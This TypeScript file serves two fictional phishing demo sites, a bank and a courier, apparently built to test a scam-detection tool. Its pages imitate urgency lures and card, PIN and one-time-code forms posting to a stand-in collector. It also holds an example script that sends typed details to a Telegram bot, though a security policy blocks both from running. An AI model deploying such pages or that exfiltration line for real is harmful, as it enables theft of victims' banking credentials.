// Made-up scam sites for showing what ScamCheck catches: a bank, and with SITE=parcel a courier.
// They imitate no real organisation, keep nothing, and tell the browser never to send what is typed.
import http from "node:http";

// Not a number anyone can own. Every page prints it, so the scams can be linked.
const PHONE = "0800 000 0000";

const HEADERS = {
  "content-type": "text/html; charset=utf-8",
  // form-action 'none' makes the browser itself refuse to submit anything.
  "content-security-policy": "default-src 'none'; style-src 'unsafe-inline'; form-action 'none'",
  "x-robots-tag": "noindex, nofollow",
};

const page = (title: string, body: string) => `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title>
<style>
body{margin:0;font-family:system-ui,sans-serif;background:#f4f6fb;color:#14213d}
.demo{background:#ffd166;padding:8px 16px;font-size:13px;text-align:center}
header{background:#1d3557;color:#fff;padding:18px 16px;font-size:22px;font-weight:700}
main{max-width:420px;margin:0 auto;padding:16px}
label{display:block;margin:14px 0 4px}
input{width:100%;box-sizing:border-box;margin-top:9px;padding:12px;font-size:16px;border:1px solid #9aa;border-radius:8px}
.button{display:block;width:100%;box-sizing:border-box;margin-top:18px;padding:14px;background:#c1121f;color:#fff;border:0;border-radius:8px;font-size:16px;text-align:center;text-decoration:none}
footer{margin-top:28px;font-size:13px;color:#555}
</style></head>
<body>
<div class="demo">ScamCheck demo page. Not a real bank. Nothing you type is sent.</div>
<header>Jollypenny Bank</header>
<main>${body}<footer>Customer care: ${PHONE}</footer></main>
</body>
</html>`;

const box = (label: string, name: string, type = "text") =>
  `<label>${label}<input type="${type}" name="${name}" autocomplete="off"></label>`;

// What a real scam kit does. The security policy above stops this from ever running.
const KIT = `<script>
const send = (details) => fetch("https://api.telegram.org/botDEMO/sendMessage?text=" + details);</script>`;

export const PAGES: Record<string, string> = {
  "/": page("Account restricted", `<h2>Your account has been restricted</h2>
<p>Unusual activity was found. Verify within 24 hours or your account will be blocked.</p>
<a class="button" href="/signin">Verify my account</a>`),
  "/signin": page("Sign in", `<h2>Sign in to verify</h2>
<form>${box("Account number", "account")}${box("Password", "password", "password")}</form>
<a class="button" href="/confirm">Continue</a>`),
  "/confirm": page("Confirm it is you", `<h2>Confirm it is you</h2>
<form action="https://collect.example.net/grab">${box("Card number", "cardnumber")}${box("Card PIN", "pin", "password")}${box("One-time code", "otp")}
<button class="button">Verify</button></form>
${KIT}`),
  "/gift": page("Christmas reward", `<h2>You have won a Christmas reward</h2>
<p>50,000 naira is waiting. Claim it before midnight.</p>
<a class="button" href="/confirm">Claim my reward</a>`),
};

// A second scam by the "same people": another trade and another look, the same number and the same collector.
const parcel = (title: string, body: string) => `<!doctype html>
<html lang="en">
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${title}</title>
<style>
body{margin:0;font-family:Georgia,serif;background:#fff8ec;color:#3b2a1a}
.demo{background:#3b2a1a;color:#fff;padding:8px 16px;font-size:13px;text-align:center}
nav{padding:16px;border-bottom:4px solid #e07a1f;font-size:24px;font-style:italic}
section{max-width:460px;margin:16px auto;padding:20px;background:#fff;border:1px solid #e6d3b8}
table{width:100%;border-collapse:collapse}
td{padding:8px 0;border-bottom:1px dashed #e6d3b8}
label{display:block;margin:14px 0 4px}
input{width:100%;box-sizing:border-box;padding:12px;font-size:16px;border:1px solid #b98}
.button{display:block;width:100%;box-sizing:border-box;margin-top:18px;padding:14px;background:#e07a1f;color:#fff;border:0;font-size:16px;text-align:center;text-decoration:none}
</style></head>
<body>
<div class="demo">ScamCheck demo page. Not a real courier. Nothing you type is sent.</div>
<nav>Wobblegoose Parcels</nav>
<section>${body}</section>
<section><strong>Need help?</strong><p>Call our dispatch desk on ${PHONE}</p></section>
</body>
</html>`;

export const PARCEL_PAGES: Record<string, string> = {
  "/": parcel("Parcel on hold", `<h1>Your parcel is on hold</h1>
<table><tr><td>Reference</td><td>WG-DEMO</td></tr><tr><td>Status</td><td>Waiting for redelivery fee</td></tr><tr><td>Amount due</td><td>1,200 naira</td></tr></table>
<p>Pay today or your parcel will be returned to the sender.</p>
<a class="button" href="/pay">Continue to payment</a>`),
  "/pay": parcel("Pay redelivery fee", `<h1>Redelivery fee</h1>
<form action="https://collect.example.net/grab">${box("Card number", "cardnumber")}${box("Card PIN", "pin", "password")}${box("One-time code", "otp")}
<button class="button">Pay 1,200 naira</button></form>
${KIT}`),
};

export const createDemoSite = (pages: Record<string, string> = PAGES) =>
  http.createServer((req, res) => {
    const found = req.method === "GET" ? pages[(req.url ?? "").split("?")[0]!] : undefined;
    res.writeHead(found ? 200 : 404, HEADERS).end(found ?? "Not found");
  });

if (process.argv[1]?.endsWith("demo/site.js")) {
  createDemoSite(process.env.SITE === "parcel" ? PARCEL_PAGES : PAGES).listen(Number(process.env.PORT ?? 8080), () => console.log("demo site listening"));
}
